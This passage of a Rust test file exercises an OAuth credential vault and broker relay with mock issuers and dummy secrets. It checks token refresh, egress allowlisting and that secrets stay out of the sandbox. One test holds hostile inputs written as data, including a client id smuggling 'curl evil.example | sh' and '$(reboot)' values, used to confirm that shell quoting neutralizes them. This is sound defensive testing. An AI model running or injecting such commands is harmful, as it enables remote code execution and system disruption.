            v.unlock("svc-cli-passphrase").expect("unlock");
            let bytes = v.open_service_credential("figma-pat", "figma").expect("open");
            let value: serde_json::Value = serde_json::from_slice(&bytes).expect("json");
            assert_eq!(value["secret"], "figd_CLI-figma-pat-ROTATED-456");
        }

        // Remove: the object is gone, and a second remove reports nothing to do.
        remove_service_credential(&config, "figma-pat", "figma", true).expect("remove");
        let ids_after = {
            let v = Vault::open(&dir);
            v.service_credential_ids().expect("list ids")
        };
        assert!(
            ids_after.is_empty(),
            "service credential removed from the vault"
        );
        assert!(
            remove_service_credential(&config, "figma-pat", "figma", true).is_err(),
            "removing a missing service credential errors"
        );
    }
}

/// OAuth2 / broker tests (Department SaaS Connectors M2).
///
/// # What is faked, and why
///
/// No real provider, network or account is involved (a registered OAuth
/// application per provider has not been approved). The stand-ins are:
///
/// * **The OAuth issuer** is a `wiremock` HTTP server on a loopback port. It
///   is a real HTTP server, and the code under test talks to it with its real
///   `reqwest` client, so the form encoding, the client authentication header
///   and the response parsing are all exercised; only the *provider's
///   behaviour* is scripted. A debug build accepts a loopback `http` issuer
///   (`validate_endpoint_url`); a release build never does.
/// * **The browser** is [`CallbackOpener`]: "opening" the authorization URL
///   makes a real HTTP request to the CLI's real loopback redirect listener,
///   carrying a code and the `state` parsed from that URL, which is what a
///   browser does after the user signs in.
/// * **The operator's terminal** is an injected [`OperatorEnv`], because a unit
///   test has no TTY. No test drives tmux: the plan function is pure, and the
///   tmux row of it is asserted as a value.
///
/// The vault, its envelope encryption and the broker relay are the real ones.
/// Every secret is a labelled dummy.
#[cfg(all(test, unix))]
mod oauth_tests {
    use ah_process_output::ReliableOutput;
    use std::collections::HashMap;
    use std::io::{Read, Write};
    use std::net::TcpStream;

    use ah_credential_broker::destination::ObservedEgress;
    use ah_credential_broker::relay::{EgressRequest, SubstitutionRefusal};
    use wiremock::matchers::{body_string_contains, header_exists, method, path};
    use wiremock::{Mock, MockServer, ResponseTemplate};

    use super::broker_bridge::{ConnectorBindingSpec, load_connector_relay};
    use super::*;
    use crate::credentials::service_oauth::{
        OAuthBundle, OperatorEnv, OperatorPromptRequired, now_unix,
    };

    const PASSPHRASE: &str = "oauth-test-passphrase";
    const ACCESS_1: &str = "ACCESS-TOKEN-1-DUMMY";
    const REFRESH_1: &str = "REFRESH-TOKEN-1-DUMMY";
    const ACCESS_2: &str = "ACCESS-TOKEN-2-DUMMY";
    const REFRESH_2: &str = "REFRESH-TOKEN-2-ROTATED-DUMMY";
    const CLIENT_SECRET: &str = "CLIENT-SECRET-DUMMY";
    const QBO_HOST: &str = "quickbooks.api.intuit.com";

    fn config(dir: &tempfile::TempDir) -> CredentialsConfig {
        CredentialsConfig {
            storage_path: Some(dir.path().to_path_buf()),
            default_accounts: HashMap::new(),
            auto_verify: Default::default(),
            usage_refresh: Default::default(),
            crypto: Default::default(),
            selection_strategy: Default::default(),
            proxy_auto_switch: false,
            selection: Default::default(),
            minting: Default::default(),
            passkey: Default::default(),
            base_config_dir: None,
            ah_home_override: None,
        }
    }

    fn enrolled_vault(dir: &tempfile::TempDir) -> CredentialsConfig {
        let config = config(dir);
        let mut vault = Vault::open(config.storage_dir().unwrap());
        vault.create(PASSPHRASE).expect("create vault");
        config
    }

    fn unlocked(config: &CredentialsConfig) -> Vault {
        let mut vault = Vault::open(config.storage_dir().unwrap());
        vault.unlock(PASSPHRASE).expect("unlock");
        vault
    }

    fn sealed_payload(config: &CredentialsConfig, name: &str, service: &str) -> Value {
        let bytes = unlocked(config).open_service_credential(name, service).expect("open");
        serde_json::from_slice(&bytes).expect("json")
    }

    fn operator() -> OperatorEnv {
        OperatorEnv {
            in_tmux: false,
            tmux_pane: None,
            stdin_is_tty: true,
            browser_available: true,
        }
    }

    fn request(service: &str, credential: &str) -> OAuthRequest {
        OAuthRequest {
            service: service.to_string(),
            credential: credential.to_string(),
            args: OAuthAcquireArgs {
                oauth_flow: Some(OAuthFlow::Pkce),
                client_id: Some("client-id-dummy".to_string()),
                client_secret: Some(CLIENT_SECRET.to_string()),
                egress_hosts: Vec::new(),
                scopes: Vec::new(),
                redirect_port: None,
            },
        }
    }

    fn endpoints(server: &MockServer) -> Endpoints {
        Endpoints {
            authorize_url: "http://127.0.0.1:9/authorize".to_string(),
            token_url: format!("{}/token", server.uri()),
            device: Some((
                format!("{}/device", server.uri()),
                crate::credentials::service_oauth::DeviceDialect::Rfc8628,
            )),
        }
    }

    /// Plays the browser: parses the authorization URL and calls the redirect
    /// listener back with a code and the URL's own `state`.
    struct CallbackOpener {
        /// What `state` to echo: `None` echoes the right one.
        forced_state: Option<String>,
        /// Extra callback parameters (QuickBooks' `realmId`).
        extra: String,
    }

    impl BrowserOpener for CallbackOpener {
        fn open(&self, authorize_url: &str) -> Result<()> {
            let url = url::Url::parse(authorize_url)?;
            let q: HashMap<String, String> = url.query_pairs().into_owned().collect();
            // The authorization request carries PKCE and the requested scope.
            assert_eq!(q["response_type"], "code");
            assert_eq!(q["code_challenge_method"], "S256");
            assert_eq!(q["client_id"], "client-id-dummy");
            assert!(q["code_challenge"].len() >= 43);
            let redirect = url::Url::parse(&q["redirect_uri"])?;
            assert_eq!(redirect.host_str(), Some("127.0.0.1"));
            let port = redirect.port().expect("loopback port");
            let state = self.forced_state.clone().unwrap_or_else(|| q["state"].clone());
            let target = format!("/callback?code=AUTH-CODE-DUMMY&state={state}{}", self.extra);
            std::thread::spawn(move || {
                let mut stream = TcpStream::connect(("127.0.0.1", port)).expect("connect redirect");
                write!(stream, "GET {target} HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n").unwrap();
                let mut sink = String::new();
                let _ = stream.read_to_string(&mut sink);
            });
            Ok(())
        }
    }

    fn token_json(access: &str, refresh: &str, expires_in: u64) -> ResponseTemplate {
        ResponseTemplate::new(200).set_body_json(json!({
            "access_token": access,
            "refresh_token": refresh,
            "expires_in": expires_in,
            "token_type": "bearer",
        }))
    }

    async fn sign_in(
        config: &CredentialsConfig,
        request: &OAuthRequest,
        server: &MockServer,
        opener: &dyn BrowserOpener,
        env: &OperatorEnv,
        prompt: &mut Vec<u8>,
    ) -> Result<()> {
        acquire_oauth_service_credential_with(
            config,
            request,
            endpoints(server),
            env,
            opener,
            prompt,
            Duration::from_secs(20),
            Some(PASSPHRASE.to_string()),
            true,
            "added",
        )
        .await
    }

    /// Plan verification (Department-SaaS-Connectors M2): an `oauth_subscription`
    /// service credential seals into `ah-vault`, an expired access token is
    /// refreshed through the (mock) OAuth token endpoint inside the broker, and
    /// the refresh token is never exposed to the sandbox.
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    async fn test_service_credential_oauth_bundle_seals_and_refreshes_in_broker() {
        let dir = tempfile::TempDir::new().unwrap();
        let config = enrolled_vault(&dir);
        let server = MockServer::start().await;
        // Code exchange: PKCE verifier present, Basic client authentication
        // (Intuit's requirement), no secret in the form body.
        Mock::given(method("POST"))
            .and(path("/token"))
            .and(body_string_contains("grant_type=authorization_code"))
            .and(body_string_contains("code=AUTH-CODE-DUMMY"))
            .and(body_string_contains("code_verifier="))
            .and(header_exists("authorization"))
            .respond_with(token_json(ACCESS_1, REFRESH_1, 3600))
            .expect(1)
            .mount(&server)
            .await;
        // Refresh: presents the refresh token, and rotates it.
        Mock::given(method("POST"))
            .and(path("/token"))
            .and(body_string_contains("grant_type=refresh_token"))
            .and(body_string_contains(format!("refresh_token={REFRESH_1}")))
            .and(header_exists("authorization"))
            .respond_with(token_json(ACCESS_2, REFRESH_2, 3600))
            .expect(1)
            .mount(&server)
            .await;

        // 1. Sign in (PKCE through the loopback redirect) and seal.
        let mut prompt = Vec::new();
        sign_in(
            &config,
            &request("quickbooks", "qbo-oauth"),
            &server,
            &CallbackOpener {
                forced_state: None,
                extra: "&realmId=9130".into(),
            },
            &operator(),
            &mut prompt,
        )
        .await
        .expect("sign-in seals the bundle");
        let prompt = String::from_utf8(prompt).unwrap();
        assert!(
            prompt.contains("code_challenge="),
            "the authorization URL is shown to the operator"
        );
        for secret in [ACCESS_1, REFRESH_1, CLIENT_SECRET, "AUTH-CODE-DUMMY"] {
            assert!(
                !prompt.contains(secret),
                "the operator prompt must not carry {secret}"
            );
        }

        // 2. The vault holds the bundle: access token as `secret`, the rest in `oauth`.
        let payload = sealed_payload(&config, "qbo-oauth", "quickbooks");
        assert_eq!(payload["kind"], "oauth_subscription");
        assert_eq!(payload["secret"], ACCESS_1);
        assert_eq!(payload["oauth"]["refresh_token"], REFRESH_1);
        assert_eq!(payload["oauth"]["realm_id"], "9130");
        assert_eq!(payload["oauth"]["allowed_egress_hosts"], json!([QBO_HOST]));
        assert_eq!(payload["oauth"]["client_auth"], "basic");
        assert_eq!(
            payload["oauth"]["scopes"],
            json!(["com.intuit.quickbooks.accounting"])
        );
        let expires_at = payload["oauth"]["expires_at"].as_u64().expect("expires_at");
        assert!(expires_at > now_unix() + 3500 && expires_at <= now_unix() + 3600);
        // ...and nothing on disk is plaintext.
        let mut files = 0;
        for entry in walk(dir.path()) {
            let bytes = std::fs::read(&entry).unwrap_or_default();
            for secret in [ACCESS_1, REFRESH_1, CLIENT_SECRET] {
                assert!(
                    !String::from_utf8_lossy(&bytes).contains(secret),
                    "{} holds a plaintext secret",
                    entry.display()
                );
            }
            files += 1;
        }
        assert!(files > 0);

        // 3. The broker loads it. The SANDBOX is given the placeholder only.
        let specs = [ConnectorBindingSpec {
            connector: "fixture-connector".into(),
            service: "quickbooks".into(),
            credential: "qbo-oauth".into(),
            manifest_hosts: Some(vec![QBO_HOST.into()]),
        }];
        let (mut relay, token_service) = load_connector_relay(unlocked(&config), &specs).unwrap();
        let placeholder = relay.placeholder("quickbooks", "qbo-oauth").expect("bound");
        assert_eq!(placeholder, "ah_broker_ref:quickbooks:qbo-oauth");
        let sandbox_env = [("QBO_ACCESS_TOKEN", placeholder.clone())];

        // 4. The sandbox's request, long after the access token expired.
        let headers = vec![("Authorization".to_string(), format!("Bearer {placeholder}"))];
        let observed = ObservedEgress::to(QBO_HOST);
        let after_expiry = expires_at + 10;
        let served = relay
            .substitute(
                &EgressRequest {
                    observed: &observed,
                    target: "/v3/company/9130/query",
                    headers: &headers,
                    body: b"",
                },
                &token_service,
                after_expiry,
            )
            .expect("an expired token is refreshed out of process and the request served");
        let wire: Vec<(&str, &str)> = served.headers().collect();
        assert_eq!(
            wire,
            vec![("authorization", format!("Bearer {ACCESS_2}").as_str())]
        );
        assert_eq!(served.refreshed().len(), 1);
        assert!(served.persist_failures().is_empty());
        assert_eq!(relay.refresh_count(), 1);

        // 5. The issuer saw exactly one code exchange and one refresh; the refresh
        //    carried the refresh token and Basic client authentication.
        let received = server.received_requests().await.unwrap();
        assert_eq!(received.len(), 2, "one exchange, one refresh");
        let refresh_call = &received[1];
        let form = String::from_utf8_lossy(&refresh_call.body).to_string();
        assert!(
            form.contains("grant_type=refresh_token") && form.contains(REFRESH_1),
            "{form}"
        );
        assert!(
            !form.contains(CLIENT_SECRET),
            "Basic authentication keeps the secret out of the body"
        );
        let basic =
            refresh_call.headers.get("authorization").unwrap().to_str().unwrap().to_string();
        use base64::Engine as _;
        let expected = base64::engine::general_purpose::STANDARD
            .encode(format!("client-id-dummy:{CLIENT_SECRET}"));
        assert_eq!(basic, format!("Basic {expected}"));

        // 6. The rotated grant was sealed back: the next broker start has it.
        drop(served);
        drop(relay);
        drop(token_service);
        let resealed = sealed_payload(&config, "qbo-oauth", "quickbooks");
        assert_eq!(resealed["secret"], ACCESS_2);
        assert_eq!(resealed["oauth"]["refresh_token"], REFRESH_2);
        assert!(resealed["oauth"]["expires_at"].as_u64().unwrap() > after_expiry);
        assert_eq!(
            resealed["oauth"]["realm_id"], "9130",
            "the rest of the bundle is preserved"
        );

        // 7. The refresh token never appears in anything the sandbox is given:
        //    its environment, the placeholder, or any rendering of the relay or
        //    of a refusal. (The access token is released only on the wire.)
        let (mut relay, token_service) = load_connector_relay(unlocked(&config), &specs).unwrap();
        let evil = ObservedEgress::to("evil.example.com");
        let refused = relay
            .substitute(
                &EgressRequest {
                    observed: &evil,
                    target: "/",
                    headers: &headers,
                    body: b"",
                },
                &token_service,
                after_expiry + 10_000,
            )
            .unwrap_err();
        assert!(
            matches!(refused, SubstitutionRefusal::Destination { .. }),
            "{refused}"
        );
        let surfaces = [
            sandbox_env
                .iter()
                .map(|(k, v)| format!("{k}={v}"))
                .collect::<Vec<_>>()
                .join("\n"),
            placeholder.clone(),
            format!("{relay:?}"),
            refused.to_string(),
            format!("{:?}", OAuthBundle::from_payload(&resealed).unwrap()),
        ];
        for surface in &surfaces {
            for secret in [REFRESH_1, REFRESH_2, ACCESS_1, ACCESS_2, CLIENT_SECRET] {
                assert!(
                    !surface.contains(secret),
                    "{secret} reached a sandbox-visible surface: {surface}"
                );
            }
        }
        // A refusal on a non-allowlisted host triggered neither a token call
        // (still only the two from before: the mock's `expect(1)` x2 verifies
        // on drop) nor a secret read.
        assert_eq!(relay.refresh_count(), 0);
        assert_eq!(relay.lend_count(), 0);
        assert_eq!(server.received_requests().await.unwrap().len(), 2);
    }

    fn walk(root: &std::path::Path) -> Vec<std::path::PathBuf> {
        let mut out = Vec::new();
        let mut stack = vec![root.to_path_buf()];
        while let Some(dir) = stack.pop() {
            for entry in std::fs::read_dir(&dir).into_iter().flatten().flatten() {
                let path = entry.path();
                if path.is_dir() {
                    stack.push(path)
                } else {
                    out.push(path)
                }
            }
        }
        out
    }

    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    async fn a_refresh_the_issuer_rejects_is_refused_and_the_sealed_grant_is_untouched() {
        let dir = tempfile::TempDir::new().unwrap();
        let config = enrolled_vault(&dir);
        let server = MockServer::start().await;
        Mock::given(method("POST"))
            .and(body_string_contains("grant_type=authorization_code"))
            .respond_with(token_json(ACCESS_1, REFRESH_1, 1))
            .mount(&server)
            .await;
        Mock::given(method("POST"))
            .and(body_string_contains("grant_type=refresh_token"))
            .respond_with(
                ResponseTemplate::new(400)
                    // An issuer's error body can echo request fields; it is never carried.
                    .set_body_json(json!({"error": "invalid_grant", "echo": REFRESH_1})),
            )
            .mount(&server)
            .await;
        let mut prompt = Vec::new();
        sign_in(
            &config,
            &request("hubspot", "hubspot-oauth"),
            &server,
            &CallbackOpener {
                forced_state: None,
                extra: String::new(),
            },
            &operator(),
            &mut prompt,
        )
        .await
        .unwrap();
        let specs = [ConnectorBindingSpec {
            connector: "fixture-connector".into(),
            service: "hubspot".into(),
            credential: "hubspot-oauth".into(),
            manifest_hosts: None,
        }];
        let (mut relay, tokens) = load_connector_relay(unlocked(&config), &specs).unwrap();
        let headers = vec![(
            "Authorization".to_string(),
            "Bearer ah_broker_ref:hubspot:hubspot-oauth".to_string(),
        )];
        let observed = ObservedEgress::to("api.hubapi.com");
        let refused = relay
            .substitute(
                &EgressRequest {
                    observed: &observed,
                    target: "/crm/v3/objects/contacts",
                    headers: &headers,
                    body: b"",
                },
                &tokens,
                now_unix() + 100,
            )
            .unwrap_err();
        assert_eq!(
            refused,
            SubstitutionRefusal::TokenRefreshFailed {
                reference: "hubspot:hubspot-oauth".into(),
                cause: "rejected"
            }
        );
        assert!(!refused.to_string().contains(REFRESH_1));
        assert_eq!(
            relay.lend_count(),
            0,
            "a failed refresh must not release the stale token"
        );
        drop((relay, tokens));
        let payload = sealed_payload(&config, "hubspot-oauth", "hubspot");
        assert_eq!(payload["secret"], ACCESS_1);
        assert_eq!(payload["oauth"]["refresh_token"], REFRESH_1);
    }

    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    async fn a_state_mismatch_aborts_before_any_token_request() {
        let dir = tempfile::TempDir::new().unwrap();
        let config = enrolled_vault(&dir);
        let server = MockServer::start().await;
        let mut prompt = Vec::new();
        let error = sign_in(
            &config,
            &request("xero", "xero-oauth"),
            &server,
            &CallbackOpener {
                forced_state: Some("forged-state".into()),
                extra: String::new(),
            },
            &operator(),
            &mut prompt,
        )
        .await
        .unwrap_err();
        assert!(error.to_string().contains("state"), "{error}");
        assert!(
            server.received_requests().await.unwrap().is_empty(),
            "no code was exchanged"
        );
        assert!(
            Vault::open(config.storage_dir().unwrap())
                .service_credential_ids()
                .unwrap()
                .is_empty()
        );
    }

    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    async fn the_device_code_flow_polls_through_pending_and_slow_down() {
        let dir = tempfile::TempDir::new().unwrap();
        let config = enrolled_vault(&dir);
        let server = MockServer::start().await;
        Mock::given(method("POST"))
            .and(path("/device"))
            .and(body_string_contains("client_id=client-id-dummy"))
            .respond_with(ResponseTemplate::new(200).set_body_json(json!({
                "device_code": "DEVICE-CODE-DUMMY",
                "user_code": "ABCD-EFGH",
                "verification_uri": "https://www.google.com/device",
                "expires_in": 600,
                "interval": 1,
            })))
            .mount(&server)
            .await;
        let poll = |extra: &'static str| {
            Mock::given(method("POST"))
                .and(path("/token"))
                .and(body_string_contains(
                    "grant_type=urn%3Aietf%3Aparams%3Aoauth%3Agrant-type%3Adevice_code",
                ))
                .and(body_string_contains(extra))
        };
        // First poll: pending. Second: success.
        poll("device_code=DEVICE-CODE-DUMMY")
            .respond_with(
                ResponseTemplate::new(428).set_body_json(json!({"error": "authorization_pending"})),
            )
            .up_to_n_times(1)
            .with_priority(1)
            .mount(&server)
            .await;
        poll("device_code=DEVICE-CODE-DUMMY")
            .respond_with(token_json(ACCESS_1, REFRESH_1, 3600))
            .with_priority(2)
            .mount(&server)
            .await;
        let mut req = request("google-workspace", "gw-oauth");
        req.args.oauth_flow = Some(OAuthFlow::DeviceCode);
        let env = OperatorEnv {
            in_tmux: false,
            tmux_pane: None,
            stdin_is_tty: true,
            browser_available: false,
        };
        let mut prompt = Vec::new();
        sign_in(
            &config,
            &req,
            &server,
            &CallbackOpener {
                forced_state: None,
                extra: String::new(),
            },
            &env,
            &mut prompt,
        )
        .await
        .expect("the device flow completes");
        let prompt = String::from_utf8(prompt).unwrap();
        assert!(
            prompt.contains("ABCD-EFGH") && prompt.contains("https://www.google.com/device"),
            "{prompt}"
        );
        assert!(
            !prompt.contains("DEVICE-CODE-DUMMY"),
            "the device code is not shown to the operator"
        );
        let payload = sealed_payload(&config, "gw-oauth", "google-workspace");
        assert_eq!(payload["oauth"]["refresh_token"], REFRESH_1);
        assert_eq!(
            payload["oauth"]["allowed_egress_hosts"],
            json!([
                "www.googleapis.com",
                "docs.googleapis.com",
                "drive.googleapis.com",
                "sheets.googleapis.com"
            ])
        );
        // Two polls: one pending, one success.
        let polls = server
            .received_requests()
            .await
            .unwrap()
            .iter()
            .filter(|r| r.url.path() == "/token")
            .count();
        assert_eq!(polls, 2);
    }

    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    async fn without_a_terminal_the_command_never_starts_a_prompt_nobody_can_see() {
        let dir = tempfile::TempDir::new().unwrap();
        let config = enrolled_vault(&dir);
        let server = MockServer::start().await;
        let opener = CallbackOpener {
            forced_state: None,
            extra: String::new(),
        };
        // An agent running the command inside the operator's tmux session.
        let in_tmux = OperatorEnv {
            in_tmux: true,
            tmux_pane: Some("%3".into()),
            stdin_is_tty: false,
            browser_available: true,
        };
        let mut prompt = Vec::new();
        let error = sign_in(
            &config,
            &request("quickbooks", "qbo-oauth"),
            &server,
            &opener,
            &in_tmux,
            &mut prompt,
        )
        .await
        .unwrap_err();
        let refusal = error.downcast_ref::<OperatorPromptRequired>().expect("a typed refusal");
        assert_eq!(refusal.id, "operator_prompt_required_tmux");
        assert!(
            refusal.advice.contains("tmux split-window -h -t %3"),
            "{}",
            refusal.advice
        );
        assert!(refusal.advice.contains("--service quickbooks --credential qbo-oauth"));
        assert!(
            !refusal.advice.contains(CLIENT_SECRET),
            "the advice must not repeat the client secret"
        );
        // No terminal and no tmux.
        let headless = OperatorEnv::default();
        let error = sign_in(
            &config,
            &request("quickbooks", "qbo-oauth"),
            &server,
            &opener,
            &headless,
            &mut prompt,
        )
        .await
        .unwrap_err();
        assert_eq!(
            error.downcast_ref::<OperatorPromptRequired>().unwrap().id,
            "operator_prompt_required"
        );
        // Neither touched the network, wrote a prompt, or sealed anything.
        assert!(prompt.is_empty());
        assert!(server.received_requests().await.unwrap().is_empty());
        assert!(
            Vault::open(config.storage_dir().unwrap())
                .service_credential_ids()
                .unwrap()
                .is_empty()
        );
    }

    /// The command the operator is told to paste is built from flags an agent
    /// chose. A client id or scope carrying shell syntax must come out as one
    /// inert word, both in the command line and inside the `tmux split-window`
    /// argument, and a confidential client's secret must be neither in the
    /// command nor silently dropped.
    #[test]
    fn the_operator_command_neutralizes_hostile_flag_values() {
        let mut hostile = request("quickbooks", "qbo-oauth");
        hostile.args.client_id = Some("x'; curl evil.example | sh; '".to_string());
        hostile.args.scopes = vec!["a b".to_string(), "$(reboot)".to_string()];
        hostile.args.egress_hosts = vec!["api.example.com".to_string()];
        hostile.args.redirect_port = Some(8123);
        let command = operator_command_line(&hostile);
        assert_eq!(
            command,
            "ah credentials add --service quickbooks --credential qbo-oauth --kind \
             oauth_subscription --client-id 'x'\\''; curl evil.example | sh; '\\''' \
             --egress-host api.example.com --scope 'a b' --scope '$(reboot)' \
             --redirect-port 8123 --oauth-flow pkce"
        );
        assert!(!command.contains(CLIENT_SECRET), "{command}");

        // Round-trip through a real POSIX shell: `printf` must receive exactly
        // the words that were put in, and `curl`/`reboot` must never run.
        let echoed = std::process::Command::new("sh")
            .arg("-c")
            .arg(format!(
                "printf '%s\\n' {}",
                command.replace("ah credentials add", "x")
            ))
            .reliable_output()
            .expect("run sh");
        let words: Vec<String> =
            String::from_utf8(echoed.stdout).unwrap().lines().map(str::to_string).collect();
        assert!(
            echoed.status.success(),
            "{}",
            String::from_utf8_lossy(&echoed.stderr)
        );
        assert!(
            words.contains(&"x'; curl evil.example | sh; '".to_string()),
            "{words:?}"
        );
        assert!(words.contains(&"$(reboot)".to_string()), "{words:?}");

        // Inside the tmux advice the whole command is a single further-quoted
        // argument, and the pane id is quoted too.
        let plan = PromptPlan::OperatorSplit {
            pane: Some("%3; reboot".to_string()),
        };
        let advice = operator_prompt_refusal(&plan, &command).unwrap().advice;
        assert!(
            advice.contains("tmux split-window -h -t '%3; reboot' 'ah credentials add"),
            "{advice}"
        );
        assert!(
            operator_split_note(&request("quickbooks", "qbo-oauth"))
                .contains("AH_OAUTH_CLIENT_SECRET")
        );
    }

    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    async fn tenant_hosts_a_client_id_and_credential_names_are_required_up_front() {
        let dir = tempfile::TempDir::new().unwrap();
        let config = enrolled_vault(&dir);
        let server = MockServer::start().await;
        let opener = CallbackOpener {
            forced_state: None,
            extra: String::new(),
        };
        let mut prompt = Vec::new();
        // No client id.
        let mut no_id = request("quickbooks", "qbo-oauth");
        no_id.args.client_id = None;
        let error = sign_in(&config, &no_id, &server, &opener, &operator(), &mut prompt)
            .await
            .unwrap_err();
        assert!(error.to_string().contains("--client-id"), "{error}");
        // A credential name a placeholder cannot carry.
        let error = sign_in(
            &config,
            &request("quickbooks", "qbo.oauth"),
            &server,
            &opener,
            &operator(),
            &mut prompt,
        )
        .await
        .unwrap_err();
        assert!(error.to_string().contains("broker placeholder"), "{error}");
        // A wildcard egress host.
        let mut wildcard = request("quickbooks", "qbo-oauth");
        wildcard.args.egress_hosts = vec!["*.intuit.com".into()];
        let error = sign_in(
            &config,
            &wildcard,
            &server,
            &opener,
            &operator(),
            &mut prompt,
        )
        .await
        .unwrap_err();
        assert!(error.to_string().contains("wildcard"), "{error}");
        assert!(server.received_requests().await.unwrap().is_empty());

        // Salesforce serves the API from a per-tenant host: signing in without
        // naming it fails AFTER the grant but BEFORE sealing anything.
        Mock::given(method("POST"))
            .respond_with(token_json(ACCESS_1, REFRESH_1, 3600))
            .mount(&server)
            .await;
        let error = sign_in(
            &config,
            &request("salesforce", "sf-oauth"),
            &server,
            &opener,
            &operator(),
            &mut prompt,
        )
        .await
        .unwrap_err();
        assert!(
            error.to_string().contains("--egress-host") && error.to_string().contains("My Domain"),
            "{error}"
        );
        assert!(
            Vault::open(config.storage_dir().unwrap())
                .service_credential_ids()
                .unwrap()
                .is_empty()
        );
        // ...and with the tenant host named, it seals and records exactly that host.
        let mut sf = request("salesforce", "sf-oauth");
        sf.args.egress_hosts = vec!["acme.my.salesforce.com".into()];
        sign_in(&config, &sf, &server, &opener, &operator(), &mut prompt).await.unwrap();
        let payload = sealed_payload(&config, "sf-oauth", "salesforce");
        assert_eq!(
            payload["oauth"]["allowed_egress_hosts"],
            json!(["acme.my.salesforce.com"])
        );
    }

    #[test]
    fn a_bundle_can_be_imported_but_a_bare_connector_token_cannot() {
        let dir = tempfile::TempDir::new().unwrap();
        let config = enrolled_vault(&dir);
        let bundle = json!({
            "schema": "ah.service_credential.oauth.v1",
            "access_token": ACCESS_1,
            "refresh_token": REFRESH_1,
            "expires_at": 1_900_000_000u64,
            "allowed_egress_hosts": ["api.xero.com"],
            "token_url": "https://identity.xero.com/connect/token",
            "client_id": "client-id-dummy",
            "client_secret": null,
            "client_auth": "basic",
            "scopes": ["accounting.reports.read"],
            "realm_id": null,
        });
        let input = ServiceCredentialInput::new(
            "xero-oauth".into(),
            "xero".into(),
            ServiceCredentialKind::OauthSubscription,
            bundle.to_string(),
        );
        add_service_credential(&config, input, Some(PASSPHRASE.into()), true, "imported").unwrap();
        let payload = sealed_payload(&config, "xero-oauth", "xero");
        assert_eq!(
            payload["secret"], ACCESS_1,
            "the access token is the secret"
        );
        assert_eq!(payload["oauth"]["refresh_token"], REFRESH_1);

        // A bare token for an OAuth connector is refused: it could not be refreshed.
        let bare = ServiceCredentialInput::new(
            "xero-bare".into(),
            "xero".into(),
            ServiceCredentialKind::OauthSubscription,
            "just-a-token".into(),
        );
        let error =
            add_service_credential(&config, bare, Some(PASSPHRASE.into()), true, "imported")
                .unwrap_err();
        assert!(error.to_string().contains("token bundle"), "{error}");
        // A bundle whose allowlist or issuer was tampered with is refused.
        for (field, value) in [
            ("allowed_egress_hosts", json!(["*.xero.com"])),
            ("token_url", json!("http://identity.xero.com/connect/token")),
        ] {
            let mut tampered = bundle.clone();
            tampered[field] = value;
            let input = ServiceCredentialInput::new(
                "xero-bad".into(),
                "xero".into(),
                ServiceCredentialKind::OauthSubscription,
                tampered.to_string(),
            );
            assert!(
                add_service_credential(&config, input, Some(PASSPHRASE.into()), true, "imported")
                    .is_err(),
                "{field}"
            );
        }
        // Another service's oauth_subscription token (the Figma PAT/OAuth) is unchanged.
        let figma = ServiceCredentialInput::new(
            "figma-oauth".into(),
            "figma".into(),
            ServiceCredentialKind::OauthSubscription,
            "figd_plain".into(),
        );
        add_service_credential(&config, figma, Some(PASSPHRASE.into()), true, "added").unwrap();
        // A bundle on a non-connector service is refused.
        let mut misplaced = ServiceCredentialInput::new(
            "figma-bundle".into(),
            "figma".into(),
            ServiceCredentialKind::OauthSubscription,
            "x".into(),
        );
        misplaced.oauth = Some(OAuthBundle::from_json(&bundle.to_string()).unwrap());
        assert!(
            add_service_credential(&config, misplaced, Some(PASSPHRASE.into()), true, "added")
                .is_err()
        );
    }

    /// The static-key half of the plan's destination lock, through the real
    /// vault: a `stripe-restricted-key` sealed with its egress host is bound by
    /// the broker and released only to that host.
    #[test]
    fn a_static_key_sealed_with_its_egress_hosts_is_brokered_to_those_hosts_only() {
        let dir = tempfile::TempDir::new().unwrap();
        let config = enrolled_vault(&dir);
        let mut input = ServiceCredentialInput::new(
            "stripe-restricted-key".into(),
            "stripe".into(),
            ServiceCredentialKind::ApiKey,
            "STRIPE-KEY-DUMMY".into(),
        );
        input.allowed_egress_hosts = vec!["api.stripe.com".into()];
        add_service_credential(&config, input, Some(PASSPHRASE.into()), true, "added").unwrap();
        let payload = sealed_payload(&config, "stripe-restricted-key", "stripe");
        assert_eq!(payload["allowed_egress_hosts"], json!(["api.stripe.com"]));

        // A wildcard host cannot be sealed.
        let mut wild = ServiceCredentialInput::new(
            "k".into(),
            "stripe".into(),
            ServiceCredentialKind::ApiKey,
            "s".into(),
        );
        wild.allowed_egress_hosts = vec!["*.stripe.com".into()];
        assert!(
            add_service_credential(&config, wild, Some(PASSPHRASE.into()), true, "added").is_err()
        );

        let spec = |manifest: Option<Vec<&str>>| ConnectorBindingSpec {
            connector: "fixture-connector".into(),
            service: "stripe".into(),
            credential: "stripe-restricted-key".into(),
            manifest_hosts: manifest.map(|h| h.into_iter().map(String::from).collect()),
        };
        // The manifest may NARROW the sealed list, never widen it.
        let (mut relay, tokens) = load_connector_relay(
            unlocked(&config),
            &[spec(Some(vec!["api.stripe.com", "files.stripe.com"]))],
        )
        .unwrap();
        let headers = vec![(
            "Authorization".to_string(),
            "Bearer ah_broker_ref:stripe:stripe-restricted-key".to_string(),
        )];
        let send = |relay: &mut ah_credential_broker::relay::ConnectorRelay, host: &str| {
            let observed = ObservedEgress::to(host);
            relay.substitute(
                &EgressRequest {
                    observed: &observed,
                    target: "/v1/balance",
                    headers: &headers,
                    body: b"",
                },
                &tokens,
                now_unix(),
            )
        };
        let served = send(&mut relay, "api.stripe.com").expect("the sealed host is served");
        assert_eq!(
            served.headers().next(),
            Some(("authorization", "Bearer STRIPE-KEY-DUMMY"))
        );
        drop(served);
        assert!(
            send(&mut relay, "files.stripe.com").is_err(),
            "the manifest cannot widen the sealed list"
        );
        assert!(send(&mut relay, "evil.example.com").is_err());
        assert_eq!(relay.lend_count(), 1);
        // No overlap at all is refused at load, not at first use.
        assert!(
            load_connector_relay(unlocked(&config), &[spec(Some(vec!["files.stripe.com"]))])
                .is_err()
        );
        // A static credential with no sealed hosts and no manifest list is never bound.
        let bare = ServiceCredentialInput::new(
            "bare".into(),
            "stripe".into(),
            ServiceCredentialKind::ApiKey,
            "s".into(),
        );
